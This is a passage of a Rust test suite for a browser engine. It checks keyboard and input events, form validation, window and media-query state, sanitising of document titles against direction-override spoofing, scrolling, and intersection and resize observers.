    w.eval("const a = document.getElementById('a'); a.onkeypress = null; a.onbeforeinput = (e) => { seen.push([e.inputType, e.data]); e.preventDefault(); }");
    assert_eq!(enter(""), "prevented");
    assert_eq!(log(), "keydown a; keypress a Enter,13,13; beforeinput a; insertLineBreak,");
    enter(r#","ctrlKey":true"#);
    assert_eq!(log(), "keydown a; keypress a Enter,10,10");
    w.eval("document.getElementById('a').onkeydown = (e) => e.preventDefault()");
    enter("");
    assert_eq!(log(), "keydown a");
    // The key's focus moved by its keydown: its keypress goes there. A link has none.
    w.eval("show('<input id=a><form id=f><input id=b></form>'); document.getElementById('a').onkeydown = () => document.getElementById('b').focus()");
    enter("");
    assert_eq!(log(), "keydown a; blur a; keypress b Enter,13,13; beforeinput b; submit f null");
    w.eval("show('<a id=a href=\"#x\">x</a>')");
    enter("");
    assert_eq!(log(), "keydown a; click a");
    // A text area: a new line, after the keypress.
    w.eval("show('<form id=f><textarea id=a></textarea></form>')");
    enter("");
    assert_eq!(log() + &w.eval("JSON.stringify(document.getElementById('a').value)"), "keydown a; keypress a Enter,13,13; beforeinput a\"\\n\"");
    // Left, a field typed in has its change event before its blur, a script's value since then included, but none when it
    // has its first value again.
    w.eval("show('<input id=a><input id=b>')");
    text("x");
    log();
    w.eval("document.getElementById('b').focus()");
    assert_eq!(log(), "change a; blur a");
    text("y");
    log();
    w.eval("document.getElementById('b').value = 'z'; document.getElementById('a').focus()");
    assert_eq!(log(), "change b; blur b");
    text("y");
    log();
    w.eval("document.getElementById('a').value = 'x'; document.getElementById('b').focus()");
    assert_eq!(log(), "blur a");
}

#[test]
fn a_typed_character_fires_keypress_before_its_input_and_a_cancelled_keypress_inserts_nothing() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        "globalThis.typed = []; const ta = document.createElement('textarea'); document.body.append(ta); ta.focus();
         for (const t of ['keydown', 'keypress', 'input']) ta.addEventListener(t, (e) => typed.push(t + ' ' + (e.key || e.data) + (t === 'keypress' ? ' ' + e.charCode : '')));",
    );
    w.call("__lily_event", r#"{"target":"active","type":"keydown","class":"keyboard","init":{"key":"a","code":"KeyA"}}"#);
    assert_eq!(w.call("__lily_event", r#"{"class":"text","init":{"data":"a"}}"#), "handled");
    assert_eq!(w.eval("typed.join() + '|' + document.querySelector('textarea').value"), "keydown a,keypress a 97,input a|a");
    // xterm.js takes the character at keypress and cancels it: nothing goes into its text area.
    w.eval("typed.length = 0; document.querySelector('textarea').addEventListener('keypress', (e) => e.preventDefault())");
    assert_eq!(w.call("__lily_event", r#"{"class":"text","init":{"data":"b"}}"#), "handled");
    assert_eq!(w.eval("typed.join() + '|' + document.querySelector('textarea').value"), "keypress b 98|a");
    // Several characters at once (an input method's text): no keypress.
    w.eval("typed.length = 0");
    w.call("__lily_event", r#"{"class":"text","init":{"data":"日本"}}"#);
    assert_eq!(w.eval("typed.join()"), "input 日本");
}

/// A field its user has changed is told to the host once it is left, as one of a form that was to be sent; a custom element's own
/// states, to the selectors scripts ask too.
#[test]
fn the_states_of_a_field_and_of_a_custom_element_are_told() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let told = |w: &World| w.eval("[...document.querySelectorAll('input,textarea')].map((e) => +e.matches(':user-valid')).join('')");
    w.eval("document.body.innerHTML = '<form id=f><input id=i><input type=checkbox id=c></form><textarea id=t></textarea>'; t.focus();");
    w.call("__lily_event", r#"{"target":"active","type":"keydown","class":"keyboard","init":{"key":"a","code":"KeyA"}}"#);
    assert_eq!(w.call("__lily_event", r#"{"class":"text","init":{"data":"a"}}"#), "handled");
    assert_eq!(told(&w), "000", "still in it");
    w.eval("t.blur()");
    assert_eq!(told(&w), "001");
    w.eval("c.click(); i.value = 'b'");
    assert_eq!(told(&w), "001", "what a script does is not its user's");
    w.eval("f.addEventListener('submit', (e) => e.preventDefault()); f.requestSubmit()");
    assert_eq!(told(&w), "111");
    assert_eq!(w.eval("i.cloneNode().matches(':user-valid') + ' ' + t.outerHTML"), "true <textarea id=\"t\"></textarea>");
    w.eval("f.reset()");
    assert_eq!(told(&w), "001");
    // Asked of one field alone, then of them all, each time something of one changed.
    let one = "(() => { const g = document.createElement('form'); g.innerHTML = '<fieldset><input required><input type=number max=5 value=3></fieldset>'; document.body.append(g);
        const [a, b] = g.elements[0].elements, said = () => [a, b, g, g.firstChild].map((e) => +e.matches(':invalid')).join('') + g.querySelectorAll('input:invalid').length + +!!a.closest('form:invalid');
        const out = [said()]; a.value = 'x'; out.push(said()); b.value = 9; out.push(said()); b.max = 10; out.push(said()); a.setCustomValidity('no'); out.push(said()); a.disabled = true; out.push(said()); g.remove(); return out.join() })()";
    assert_eq!(w.eval(one), "101111,000000,011111,000000,101111,000000");
    let states = "customElements.define('x-s', class extends HTMLElement { constructor() { super(); this.s = this.attachInternals().states; } });
        const x = document.createElement('x-s'), s = x.s; s.add('on'); s.add('a b');
        const m = () => [':state(on)', ':state(a\\\\ b)', ':state(off)'].map((q) => +x.matches(q)).join('');
        const was = m(); s.delete('on'); const then = m(); s.clear();
        [was, then, m(), s.size, String(s), s.add('z'), s.has('z'), [...s].join(), typeof CustomStateSet].join()";
    assert_eq!(w.eval(states), "110,010,000,0,[object CustomStateSet],,true,z,function");
}

/// What is wrong with a field is said to scripts as to the style sheets, one answer (Edge 159's, controle-css/forms.html has 350): its
/// flags alive, its message in the page's language, `invalid` for each wrong one, and a form with one is not sent, its first shown.
#[test]
fn a_form_with_a_wrong_field_is_not_sent() {
    let w = World::new();
    w.call("__lily_load", &PAGE.replacen("\"viewport\":", "\"language\":\"fr-FR\",\"viewport\":", 1));
    w.call("__lily_run", "");
    w.eval(
        "document.body.innerHTML = '<form id=f><input id=a value=v required><input id=b required><input id=c type=email value=z><select id=s required><option value=\"\">-<option>1</select><button id=k>k</button></form>';
         globalThis.heard = []; for (const t of ['invalid', 'submit', 'focusin']) f.addEventListener(t, (e) => { heard.push(t + ' ' + e.target.id); if (t === 'submit') e.preventDefault(); }, true);",
    );
    let heard = |w: &World| w.eval("heard.splice(0).join()");
    let flags = |w: &World, id: &str| w.eval(&format!("Object.keys(ValidityState.prototype).filter((n) => {id}.validity[n]).join()"));
    assert_eq!([flags(&w, "a"), flags(&w, "b"), flags(&w, "c"), flags(&w, "s")], ["valid", "valueMissing", "typeMismatch", "valueMissing"]);
    assert_eq!(w.eval("[b.validationMessage, a.validationMessage, b.willValidate, String(b.validity), b.validity === b.validity].join('|')"), "Veuillez remplir ce champ.||true|[object ValidityState]|true");
    assert_eq!(w.eval("[f, a, b, k].map((e) => +e.matches(':valid') + '' + +e.matches(':invalid')).join() + ' ' + f.querySelectorAll('input:invalid').length"), "01,10,01,10 2");
    assert_eq!(w.eval("a.className = 'is-valid'; a.value = ''; const of = ['', ':INVALID', ':valid'].map((s) => f.querySelectorAll('.is-valid' + s).length).join(); a.value = 'v'; of"), "1,1,0");
    assert_eq!((w.eval("f.checkValidity()"), heard(&w)), ("false".into(), "invalid b,invalid c,invalid s".into()));
    w.eval("k.click()");
    assert_eq!((heard(&w), w.eval("document.activeElement.id")), ("invalid b,invalid c,invalid s,focusin b".into(), "b".into()));
    w.eval("b.blur(); k.formNoValidate = true; k.click()");
    assert_eq!(heard(&w), "submit f");
    w.eval("k.formNoValidate = false; b.value = 'v'; c.value = 'a@b'; s.selectedIndex = 1; k.click()");
    assert_eq!(heard(&w), "submit f");
    w.eval("a.setCustomValidity('no'); f.requestSubmit()");
    assert_eq!((heard(&w), w.eval("a.validationMessage + a.validity.customError")), ("invalid a,focusin a".into(), "notrue".into()));
    w.eval("a.setCustomValidity(''); f.noValidate = true; a.value = ''; f.requestSubmit()");
    assert_eq!((heard(&w), w.eval("f.checkValidity()")), ("submit f".into(), "false".into()));
    w.eval("const d = document.createElement('input'); d.type = 'number'; d.max = 8; d.value = 9; heard.push(d.matches(':out-of-range'), d.validity.rangeOverflow, d.validationMessage)");
    assert_eq!(heard(&w), "invalid a,true,true,La valeur doit être inférieure ou égale à 8.");
    assert_eq!(w.eval("try { new ValidityState() } catch (e) { e.message }"), "Illegal constructor");
}

/// A number typed a character at a time (Edge 159's, controle-css/forms.html): what is none yet stays shown, its value empty and
/// its field wrong, and its user goes on from it; no other character than a number's goes in.
#[test]
fn a_number_half_typed_is_kept_for_its_user_to_go_on() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        "document.body.innerHTML = '<input id=n type=number>'; n.focus();
         globalThis.type = (text) => { for (const c of text) c === '<' ? document.execCommand('delete') : document.execCommand('insertText', false, c); return said(); };
         globalThis.said = () => [n.value, n.validity.badInput, n.matches(':invalid')].join();",
    );
    for (typed, said) in [("-", ",true,true"), ("5", "-5,false,false"), ("<<", ",false,false"), ("1e", ",true,true"), ("5", "1e5,false,false"), ("<", ",true,true"), ("<", "1,false,false"), ("a2b", "12,false,false"), ("<<+7", "7,false,false")] {
        assert_eq!(w.eval(&format!("type('{typed}')")), said, "{typed}");
    }
    assert_eq!(w.eval("type('e'); n.value = '3'; said()"), "3,false,false");
    assert_eq!(w.eval("type('e'); n.type = 'text'; n.type = 'number'; said()"), ",false,false");
}

/// An installed app's window as the host says it (an app with a Window Controls Overlay, its display mode, the system's
/// colour scheme): what navigator.windowControlsOverlay and media queries answer, and the events when it changes.
#[test]
fn an_apps_window_controls_overlay_display_mode_and_colour_scheme_are_the_hosts() {
    let w = World::new();
    let page = PAGE.replacen(
        "\"viewport\":[400,300,1],",
        "\"viewport\":[400,300,1],\"window\":{\"displayMode\":\"window-controls-overlay\",\"colorScheme\":\"dark\",\"wco\":{\"visible\":true,\"rect\":[0,0,262,33]}},",
        1,
    );
    w.call("__lily_load", &page);
    w.call("__lily_run", "");
    assert_eq!(
        w.eval("const o = navigator.windowControlsOverlay; const r = o.getTitlebarAreaRect();
                [o.visible, r.x, r.y, r.width, r.height, String(o), o instanceof WindowControlsOverlay, r instanceof DOMRect].join()"),
        "true,0,0,262,33,[object WindowControlsOverlay],true,true"
    );
    assert_eq!(
        w.eval("['(display-mode: window-controls-overlay)', '(display-mode: browser)', '(prefers-color-scheme: dark)', '(forced-colors: none)',
                 '(forced-colors)'].map((q) => matchMedia(q).matches).join()"),
        "true,false,true,true,false"
    );
    // Later changes: geometrychange on the overlay (a task), the lists' change events; nothing when nothing changed.
    w.eval("var heard = [];
            navigator.windowControlsOverlay.ongeometrychange = (e) => heard.push(['geometry', e.visible, e.titlebarAreaRect.width,
              e instanceof WindowControlsOverlayGeometryChangeEvent].join(' '));
            matchMedia('(prefers-color-scheme: dark)').addEventListener('change', (e) => heard.push('dark ' + e.matches));
            matchMedia('(display-mode: standalone)').onchange = (e) => heard.push('standalone ' + e.matches);
            matchMedia('(forced-colors: active)').onchange = (e) => heard.push('forced ' + e.matches);");
    w.call("__lily_window", r#"{"wco":{"visible":true,"rect":[0,0,662,33]},"colorScheme":"light"}"#);
    w.call("__lily_pump", "0");
    w.call("__lily_window", r#"{"wco":{"visible":true,"rect":[0,0,662,33]},"colorScheme":"light","forcedColors":false}"#);
    w.call("__lily_pump", "0");
    w.call("__lily_window", r#"{"wco":{"visible":false},"displayMode":"standalone","forcedColors":true}"#);
    w.call("__lily_pump", "0");
    assert_eq!(w.eval("heard.join('; ')"), "dark false; geometry true 662 true; standalone true; forced true; geometry false 0 true");
    assert_eq!(w.eval("[navigator.windowControlsOverlay.visible, navigator.windowControlsOverlay.getTitlebarAreaRect().width].join()"), "false,0");
    // The screen the window is on, as the host says it (VS Code takes innerHeight === screen.height for a full screen).
    assert_eq!(w.eval("[screen.width, screen.height, screen.availLeft, screen.availWidth, screen.availHeight].join()"), "400,300,0,400,300");
    w.call("__lily_window", r#"{"screen":[1707,960,0,0,1707,912]}"#);
    assert_eq!(w.eval("[screen.width, screen.height, screen.availTop, screen.availWidth, screen.availHeight, innerHeight === screen.height].join()"), "1707,960,0,1707,912,false");
    // A touch screen (docs/mobile.md): a finger's coarse pointer that cannot hover, told to the lists listening.
    let pointer = "['(pointer: fine)', '(pointer: coarse)', '(any-pointer)', '(hover)', '(hover: hover)', '(hover: none)'].map((q) => matchMedia(q).matches).join()";
    assert_eq!(w.eval(pointer), "true,false,true,true,true,false");
    w.eval("matchMedia('(pointer: coarse)').onchange = (e) => heard.push('coarse ' + e.matches);");
    // (And its handlers, which a page takes for one: Wikipedia, Leaflet.)
    let touch = "['ontouchstart' in window, 'ontouchstart' in document.documentElement, 'ontouchend' in document].join()";
    assert_eq!(w.eval(touch), "false,false,false");
    w.call("__lily_window", r#"{"touch":true}"#);
    w.call("__lily_pump", "0");
    assert_eq!(w.eval(touch), "true,true,true");
    assert_eq!(w.eval(pointer), "false,true,true,false,false,true");
    assert!(w.eval("heard.join('; ')").ends_with("coarse true"));
    // A user who asked the system for less motion, and who no longer does.
    let motion = "['(prefers-reduced-motion: reduce)', '(prefers-reduced-motion)', '(prefers-reduced-motion: no-preference)', '(prefers-reduced-motion: other)'].map((q) => matchMedia(q).matches).join()";
    assert_eq!(w.eval(motion), "false,false,true,false");
    w.eval("heard.length = 0; matchMedia('(prefers-reduced-motion: reduce)').onchange = (e) => heard.push('less ' + e.matches);");
    for (less, answers) in [("true", "true,true,false,false"), ("true", "true,true,false,false"), ("false", "false,false,true,false")] {
        w.call("__lily_window", &format!("{{\"reducedMotion\":{less}}}"));
        w.call("__lily_pump", "0");
        assert_eq!(w.eval(motion), answers);
    }
    assert_eq!(w.eval("heard.join('; ')"), "less true; less false");
    // Only what a browser says of the screen: its size and work area; not where the window or the screen is on the desktop.
    assert_eq!(w.eval("[screenX, screenY, screenLeft, screenTop, outerWidth === innerWidth, outerHeight === innerHeight, Object.keys(Object.getPrototypeOf(screen)).length >= 0].join()"), "0,0,0,0,true,true,true");
    // A page loaded with nothing said of its window: a browser's tab, light, no overlay.
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    assert_eq!(
        w.eval("[navigator.windowControlsOverlay.visible, matchMedia('(display-mode: browser)').matches, matchMedia('(prefers-color-scheme: light)').matches].join()"),
        "false,true,true"
    );
}

/// A browser's window (not an installed app's) as FrogLight says it: only the screen it is on. Its page sees that
/// screen, in its CSS pixels as its viewport, and stays a browser's tab (no display mode, no overlay, no event when the
/// screen changes); a window as high as its screen is what a page takes for a full screen one (VS Code's
/// detectFullscreen), a lower one is not: with the viewport standing for the screen, every window was.
#[test]
fn a_browser_windows_page_sees_the_screen_its_host_says() {
    let w = World::new();
    let page = PAGE.replacen("\"viewport\":[400,300,1],", "\"viewport\":[1300,820,2],\"window\":{\"screen\":[1512,982,0,38,1512,886]},", 1);
    w.call("__lily_load", &page);
    w.call("__lily_run", "");
    assert_eq!(
        w.eval("[screen.width, screen.height, screen.availLeft, screen.availTop, screen.availWidth, screen.availHeight, innerWidth, innerHeight].join()"),
        "1512,982,0,38,1512,886,1300,820"
    );
    // VS Code's detectFullscreen: innerHeight === screen.height, else (macOS, Linux) the outer size the screen's.
    let full_screen = "innerHeight === screen.height || (outerHeight === screen.height && outerWidth === screen.width)";
    assert_eq!(w.eval(full_screen), "false");
    assert_eq!(w.eval("[navigator.windowControlsOverlay.visible, matchMedia('(display-mode: browser)').matches].join()"), "false,true");
    // The screen changes (the window on another screen, the Dock hidden): nothing fires; the page reads it when it asks.
    w.eval("var heard = []; matchMedia('(display-mode: browser)').onchange = () => heard.push('mode');
            navigator.windowControlsOverlay.ongeometrychange = () => heard.push('geometry');");
    w.call("__lily_window", r#"{"screen":[1512,982,0,38,1512,944]}"#);
    w.call("__lily_pump", "0");
    assert_eq!(w.eval("heard.length + ' ' + screen.availHeight"), "0 944");
    // The window as large as its screen (macOS's full screen): now the page takes it for a full screen one.
    w.call("__lily_viewport", "[1512,982,2]");
    assert_eq!(w.eval(full_screen), "true");
}

/// The window's title: the main document's, said to the host at the load and when a script sets another.
#[test]
fn the_documents_title_is_said_to_the_host_at_the_load_and_when_a_script_changes_it() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    assert_eq!(w.host.titles, [""]);
    w.eval("document.title = '  main.rs  - site '; document.title = 'main.rs - site';");
    assert_eq!(w.host.titles, ["", "main.rs - site"]);
    // A document of its own (not the window's) says nothing.
    w.eval("const d = document.implementation.createHTMLDocument('other'); d.title = 'elsewhere';");
    assert_eq!(w.host.titles.len(), 2);
    // What a title bar shows: no direction override, no control character, no title longer than Chromium's.
    w.eval("document.title = 'photo\\u202Egpj.exe'; document.title = 'a\\u0007b\\u2067c\\u2069'; document.title = 'x'.repeat(100000);");
    assert_eq!(w.host.titles[2..4], ["photogpj.exe", "a bc"]);
    assert_eq!(w.host.titles[4].chars().count(), 4096);
    // Invisible characters out, the joiners kept.
    w.eval("document.title = 'Pay\\u200BPal\\uFEFF\\u2060\\u00AD'; document.title = 'a\\u200Db\\u200Cc';");
    assert_eq!(w.host.titles[5..7], ["PayPal", "a\u{200D}b\u{200C}c"]);
    // Hangul fillers, variation selectors and tag characters out.
    w.eval("document.title = 'Bank\\u3164\\u115F'; document.title = '\\u2764\\uFE0FA\\uDB40\\uDD00B';");
    assert_eq!(w.host.titles[7..9], ["Bank", "\u{2764}AB"]);
    // The rest of Default_Ignorable_Code_Point and Cf, the blank Braille pattern; a lone surrogate as U+FFFD (N2).
    w.eval("document.title = 'B\\u034Fa\\u17B4n\\u180Bk\\u2065\\u206A\\uFFF9\\uFFFB\\u2800'; document.title = 'x\\uD800y'; 0");
    assert_eq!(w.host.titles[9..11], ["Bank", "x\u{FFFD}y"]);
}

#[test]
fn the_users_scrolling_and_the_scripts_reach_scroll_y_and_one_scroll_event_a_frame() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval("var seen = []; document.addEventListener('scroll', e => seen.push('doc ' + scrollY + ' ' + e.bubbles));
            window.onscroll = () => seen.push('win ' + pageYOffset); requestAnimationFrame(() => seen.push('frame'))");
    // The host reports the user's scrolling: scrollY at once, the event at the next frame, once, before its animation
    // frame callbacks.
    w.call("__lily_scrolled", "[null,0,120]");
    w.call("__lily_scrolled", "[null,0,240]");
    assert_eq!(w.eval("scrollY + ' ' + pageYOffset + ' ' + seen.length"), "240 240 0");
    w.call("__lily_pump", "20");
    assert_eq!(w.eval("seen.join()"), "doc 240 true,win 240,frame");
    // The same place again: nothing.
    w.call("__lily_scrolled", "[null,0,240]");
    w.call("__lily_pump", "40");
    assert_eq!(w.eval("seen.length"), "3");
    // A script's scrollTo: where the host got (clamped), at once; the event at the next frame.
    w.eval("scrollTo(0, 5000)");
    assert_eq!(w.eval("scrollY"), "1000");
    w.eval("scrollBy({ top: -100 })");
    assert_eq!(w.eval("scrollY"), "900");
    w.call("__lily_pump", "60");
    assert_eq!(w.eval("seen.slice(3).join()"), "doc 900 true,win 900");
    // A box: its scrollTop from the host's report, a scroll event on it that does not bubble.
    w.eval("var box = document.getElementById('go'); box.addEventListener('scroll', e => seen.push('box ' + box.scrollTop + ' ' + e.bubbles))");
    w.call("__lily_scrolled", "[8,0,30]");
    assert_eq!(w.eval("box.scrollTop"), "30");
    w.call("__lily_pump", "80");
    assert_eq!(w.eval("seen.slice(5).join()"), "box 30 false");
    w.eval("box.scrollTop = 500");
    assert_eq!(w.eval("box.scrollTop + ' ' + box.scrollLeft"), "50 0");
    w.call("__lily_pump", "100");
    assert_eq!(w.eval("seen.slice(6).join()"), "box 50 false");
    // A host that does not say an element's overflow: the layout's (#outer scrolls, the body does not).
    assert_eq!(w.eval("getComputedStyle(document.getElementById('outer')).overflowY + ' ' + getComputedStyle(document.body).overflowY"), "auto visible");
}

/// The computed zoom is 1, Chromium's initial value, also where a style sets another (the core applies none: what the
/// page is drawn at). VS Code's getDomNodeZoomLevel, as its context menus call it on their anchor, gets 1 (it got 0 from
/// '', and its menus opened at 0,0).
#[test]
fn the_computed_zoom_is_one_as_the_page_is_drawn() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    assert_eq!(w.eval("[getComputedStyle(document.body).zoom, getComputedStyle(document.getElementById('go')).getPropertyValue('zoom')].join()"), "1,1");
    w.eval("document.getElementById('outer').style.zoom = '2'");
    assert_eq!(w.eval("document.getElementById('outer').style.zoom + ' ' + getComputedStyle(document.getElementById('outer')).zoom"), "2 1");
    let level = "(() => { let e = document.getElementById('bold'), zoom = 1.0;
        do { const z = getComputedStyle(e).zoom; if (z !== null && z !== undefined && z !== '1') zoom *= z; e = e.parentElement; }
        while (e !== null && e !== e.ownerDocument.documentElement);
        return zoom; })()";
    assert_eq!(w.eval(level), "1");
}

/// A transformed box as Edge 158 reads it (the hosts give where it is drawn, core document ABI 46): getBoundingClientRect
/// and IntersectionObserver where it is drawn, a scaled scroller clipping at its scaled padding box; offsetWidth and
/// ResizeObserver at its size as laid out.
#[test]
fn transformed_boxes_are_observed_where_they_are_drawn_and_sized_as_laid_out() {
    for no_layouts in [false, true] {
        observe_transformed_boxes(no_layouts);
    }
}

/// With a host that answers `layouts` (one question a frame for the intersection observers' elements, none for each) and
/// with one that does not.
fn observe_transformed_boxes(no_layouts: bool) {
    let mut w = World::new();
    w.host.no_layouts = no_layouts;
    // #s1 translated 250 px down; #s2 scaled by half about its centre; #box (scrolling 200 px) scaled by half about its
    // top left corner, #in 150 px into it drawn 75 px into it.
    w.host.laid_out.insert("4", Laid { rect: [0.0, 0.0, 400.0, 200.0], around: None, scrolls: None, drawn: Some([0.0, 250.0, 400.0, 200.0]) });
    w.host.laid_out.insert("5", Laid { rect: [0.0, 200.0, 400.0, 200.0], around: None, scrolls: None, drawn: Some([100.0, 250.0, 200.0, 100.0]) });
    w.host.laid_out.insert("7", Laid { rect: [0.0, 700.0, 200.0, 100.0], around: None, scrolls: Some(200.0), drawn: Some([0.0, 700.0, 100.0, 50.0]) });
    w.host.laid_out.insert("8", Laid { rect: [0.0, 850.0, 100.0, 50.0], around: Some("7"), scrolls: None, drawn: Some([0.0, 775.0, 50.0, 25.0]) });
    w.call("__lily_load", SECTIONS);
    w.call("__lily_run", "");
    w.eval(
        "var seen = [];
         const show = (es) => { for (const e of es) seen.push([e.target.id, e.isIntersecting, e.intersectionRatio, e.boundingClientRect.y, e.boundingClientRect.height].join(' ')); };
         const io = new IntersectionObserver(show, { threshold: [0, 0.25, 0.5, 1] });
         io.observe(document.getElementById('s1')); io.observe(document.getElementById('s2'));
         new IntersectionObserver(show, { root: document.getElementById('box'), threshold: [0, 1] }).observe(document.getElementById('in'));
         new ResizeObserver((es) => seen.push('size ' + es[0].contentRect.width + 'x' + es[0].contentRect.height)).observe(document.getElementById('s2'));
         var s2 = document.getElementById('s2');",
    );
    assert_eq!(
        w.eval("const r = s2.getBoundingClientRect(); [r.x, r.y, r.width, r.height, s2.offsetWidth, s2.offsetHeight, s2.offsetTop].join()"),
        "100,250,200,100,400,200,200"
    );
    // #s1 shows its top 50 px (a quarter), #s2 its top 50 of 100 (half); #in is under #box's scaled scrollport (700 to
    // 750). The resize observer sees #s2 as laid out.
    w.host.asked.clear();
    w.call("__lily_pump", "20");
    let asked = |w: &World, op: &str| w.host.asked.iter().filter(|(o, _)| o == op).count();
    assert_eq!(asked(&w, "layouts"), 1);
    // (#s2 for the resize observer, one element.)
    assert_eq!(asked(&w, "layout") == 1, !no_layouts, "{:?}", w.host.asked);
    assert_eq!(w.eval("seen.splice(0).join('|')"), "size 400x200|s1 true 0.25 250 200|s2 true 0.5 250 100|in false 0 775 25");
    // The window scrolled 200: both sections all in view.
    w.scroll(&[("null", 0.0, 200.0)]);
    w.host.asked.clear();
    w.call("__lily_pump", "40");
    // (A host without the answer is not asked again.)
    assert_eq!(asked(&w, "layouts"), !no_layouts as usize);
    assert_eq!(w.eval("seen.splice(0).join('|')"), "s1 true 1 50 200|s2 true 1 50 100");
}

/// A target drawn far from what can be seen is not looked at closely again until it comes near: a page watches thousands of
/// them. What the observers say is the same with a host that does not tell which are far.
/// The names are kept by the scripts, each once: whatever the kind of the element, its namespace, its prefix and its
/// document, and again after it goes from an HTML document to an XML one and back.
#[test]
fn an_elements_names_follow_its_document_and_its_namespace() {
    let mut w = World::new();
    w.call("__lily_load", SECTIONS);
    w.eval(
        "var html = 'http://www.w3.org/1999/xhtml', svg = 'http://www.w3.org/2000/svg';
         var xml = document.implementation.createDocument(html, 'html', null);
         var said = (e) => [e.localName, e.tagName, e.nodeName, e.prefix].join(' ');
         var all = [document.createElement('Section'), document.createElementNS(html, 'x:Section'), document.createElementNS(svg, 'linearGradient'),
           document.createElementNS(svg, 's:linearGradient'), document.createElementNS('urn:a', 'section'), document.createElementNS(null, 'section'),
           xml.createElementNS(html, 'section'), document.createElement('section'), document.createElement('my-card')];",
    );
    let first = "section SECTION SECTION |Section X:SECTION X:SECTION x|linearGradient linearGradient linearGradient |linearGradient s:linearGradient \
                 s:linearGradient s|section section section |section section section |section section section |section SECTION SECTION |my-card MY-CARD MY-CARD ";
    for _ in 0..2 {
        assert_eq!(w.eval("all.map(said).join('|')"), first);
    }
    // To an XML document and back: in small letters there.
    assert_eq!(w.eval("xml.adoptNode(all[0]); [said(all[0]), said(all[7]), all[0].matches('section'), xml.importNode(all[7]).tagName].join('|')"), "section section section |section SECTION SECTION |true|section");
    assert_eq!(w.eval("document.adoptNode(all[0]); said(all[0])"), "section SECTION SECTION ");
    assert_eq!(w.eval("[document.createTextNode('a').nodeName, document.createComment('b').nodeName, document.nodeName, document.createDocumentFragment().nodeName].join(' ')"), "#text #comment #document #document-fragment");
}

#[test]
fn a_target_far_from_the_viewport_is_looked_at_again_when_it_comes_near() {
    let mut told = vec![];
    for no_layouts in [false, true] {
        let mut w = World::new();
        w.host.no_layouts = no_layouts;
        w.host.laid_out.insert("4", Laid { rect: [0.0, 1000.0, 400.0, 200.0], around: None, scrolls: None, drawn: None });
        w.host.laid_out.insert("5", Laid { rect: [0.0, 2000.0, 400.0, 200.0], around: None, scrolls: None, drawn: None });
        w.host.laid_out.insert("7", Laid { rect: [0.0, 5000.0, 200.0, 100.0], around: None, scrolls: Some(200.0), drawn: None });
        w.host.laid_out.insert("8", Laid { rect: [0.0, 5020.0, 100.0, 50.0], around: Some("7"), scrolls: None, drawn: None });
        w.call("__lily_load", SECTIONS);
        w.call("__lily_run", "");
        // One that sees the window alone, one that sees 100 px around it, one whose root is a far box.
        w.eval(
            "var seen = [];
             const say = (name) => (es) => { for (const e of es) seen.push(name + ' ' + e.target.id + ' ' + e.isIntersecting); };
             const own = new IntersectionObserver(say('own')), wide = new IntersectionObserver(say('wide'), { rootMargin: '100px' });
             for (const id of ['s1', 's2']) { own.observe(document.getElementById(id)); wide.observe(document.getElementById(id)); }
             new IntersectionObserver(say('box'), { root: document.getElementById('box') }).observe(document.getElementById('in'));",
        );
        let mut clock = 0;
        let mut step = |w: &mut World, scroll: f64| {
            w.scroll(&[("null", 0.0, scroll)]);
            w.host.asked.clear();
            clock += 20;
            w.call("__lily_pump", &clock.to_string());
            w.eval("seen.splice(0).join('|')")
        };
        let mut all = vec![];
        // The first time, all of them are told of. Then #s1's top is 50 px under the window (300 high), then in it, then
        // back out; #s2 stays far.
        for scroll in [0.0, 100.0, 650.0, 750.0, 650.0, 0.0] {
            all.push(step(&mut w, scroll));
            // (Never looked at one by one: the host's `layout` is not asked when it answers all at once.)
            let alone = w.host.asked.iter().filter(|(op, _)| op == "layout").count();
            assert!(no_layouts || alone == 0, "{scroll}: {:?}", w.host.asked);
        }
        assert_eq!(all[1..], ["", "wide s1 true", "own s1 true", "own s1 false", "wide s1 false"]);
        assert_eq!(all[0], "own s1 false|own s2 false|wide s1 false|wide s2 false|box in true");
        if !no_layouts {
            // At rest: which are near is asked of the two far ones, their places are not.
            step(&mut w, 1.0);
            let asked: Vec<&str> = w.host.asked.iter().filter(|(op, _)| op == "layouts").map(|(_, arg)| arg.as_str()).collect();
            assert!(asked[0].starts_with("4,5;;"), "{asked:?}");
            assert!(asked.len() == 2 && !asked[1].contains('4') && !asked[1].contains('5'), "{asked:?}");
        }
        told.push(all);
    }
    assert_eq!(told[0], told[1]);
}

/// The scrolls a script asked of the host (`scroll` operations), in order.
fn scrolls_asked(w: &World) -> Vec<String> {
    w.host.asked.iter().filter(|(op, _)| op == "scroll").map(|(_, arg)| arg.clone()).collect()
}

/// Where the page or a box goes on to the left (`direction: rtl`), its scripts scroll it below zero, as in a browser: they
/// were kept at 0. The host says how far; a page that goes the other way still answers 0.
#[test]
fn scripts_scroll_to_the_left_of_where_a_page_starts() {
    let mut w = World::new();
    w.host.raw_layout.insert("8".into(), "[0,0,110,70,9,0,0,0,0,2,2,2,2,3,3,3,3,91,51,206,206,0,0,-1,0,0]".into());
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval("var box = document.getElementById('go'); scrollTo(-50, 0); box.scrollLeft = -20");
    assert_eq!(w.eval("scrollX + ' ' + box.scrollLeft"), "0 0");
    w.host.scrolls_back = true;
    w.eval("scrollTo(-300, 0); box.scrollLeft = -20");
    assert_eq!(w.eval("scrollX + ' ' + pageXOffset + ' ' + box.scrollLeft"), "-300 -300 -20");
    w.eval("scrollBy(-9999, 0); box.scrollBy({ left: 9999 })");
    assert_eq!(w.eval("scrollX + ' ' + box.scrollLeft"), "-1000 0");
    // Its bar is on its left (flag 8): its client area starts past it.
    assert_eq!(w.eval("box.clientLeft + ' ' + box.clientWidth"), "17 91");
}

/// scrollIntoView in a box drawn at half its size, as Edge 158 does it: the distance on the screen turned into the box's
/// own units (twice as far), then the window for what is left.
#[test]
fn scroll_into_view_scrolls_a_scaled_box_in_its_own_units() {
    let mut w = World::new();
